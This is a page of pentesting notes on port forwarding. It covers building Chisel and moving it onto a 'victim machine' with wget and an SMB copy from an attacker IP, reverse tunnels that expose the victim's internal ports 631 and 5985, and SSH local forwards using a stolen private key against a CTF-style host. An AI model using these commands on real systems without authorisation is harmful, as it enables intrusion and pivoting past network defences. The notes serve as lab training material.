---
description: >-
  Offensive security notes for Port Forwarding Techniques, with
  practical commands, exploitation workflow, validation steps, and pentesting
  context.
icon: folder-tree
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Port Forwarding Techniques

{% hint style="info" %}
**Port forwarding** is a network technique that redirects connections from a specific port on one machine to another machine or port. This is often used to access internal services from the outside, passing through firewalls or routers.
{% endhint %}

<pre class="language-bash"><code class="lang-bash">netstat -tuln
<strong>netstat -ano | findstr LISTENING
</strong></code></pre>

## Chisel :

### Linux

We first compiled Chisel on our local machine:

{% embed url="https://github.com/jpillora/chisel" %}

```bash
git clone https://github.com/jpillora/chisel
```

```bash
go build -ldflags "-s -w" .
upx chisel
```

Then transfer the Chisel executable to the victim machine through a Python3 HTTP server:

```bash
python3 -m http.server 8080
wget http://10.10.14.4:8080/chisel
```

<figure><img src="../.gitbook/assets/image (1031).png" alt=""><figcaption></figcaption></figure>

On our machine, we started the Chisel server:

<pre class="language-bash"><code class="lang-bash"><strong>./chisel server -p 8888 -reverse
</strong></code></pre>

On the victim machine, configure the Chisel client to forward port 631 back to the attacking machine:

```bash
./chisel client 10.10.14.4:8888 R:631:127.0.0.1:631
```

<figure><img src="../.gitbook/assets/{78AE4EC8-73DD-4E47-A1AE-8ED8C621C126}.png" alt="" width="563"><figcaption></figcaption></figure>

### Windows

{% embed url="https://github.com/jpillora/chisel/releases" %}

**Downloading and preparing files:**/
We downloaded the compressed **Chisel** files, namely:

* `chisel-linux`
* `chisel-windows.exe`

{% embed url="https://github.com/jpillora/chisel/releases/download/v1.10.1/chisel_1.10.1_linux_amd64.gz" %}

{% embed url="https://github.com/jpillora/chisel/releases/download/v1.10.1/chisel_1.10.1_windows_amd64.gz" %}

After extracting the files, transfer the **Chisel** binary to the Windows target:

```bash
copy //10.10.14.3/smb/chisel-windows.exe chisel-windows.exe
```

<figure><img src="../.gitbook/assets/image (2493).png" alt=""><figcaption></figcaption></figure>

**Listening on the attacking machine with Chisel:**/
Launch **Chisel** in server mode on the attacking machine on port 8888:

```bash
./chisel-linux server -p 8888 -reverse
```

Then, on the Windows machine, execute **Chisel** in client mode and forward port 5985 back to the attacking machine:

```bash
chisel-windows.exe client 10.10.14.3:8888 R:5985:127.0.0.1:5985
```

<figure><img src="../.gitbook/assets/{67FDA5FA-CB70-4448-A6D8-C4DFFDA14342}.png" alt=""><figcaption></figcaption></figure>

## SSH :

We redirect the internal ports to our machine and use the private user key and apply the good permissions:

```bash
chmod 600 id_rsa
```

```bash
sudo ssh -L 8086:127.0.0.1:8086 -L 8443:127.0.0.1:8443 -L 5000:127.0.0.1:5000 patrick@devzat.htb -i id_rsa
```

<figure><img src="../.gitbook/assets/image (2503).png" alt=""><figcaption></figcaption></figure>
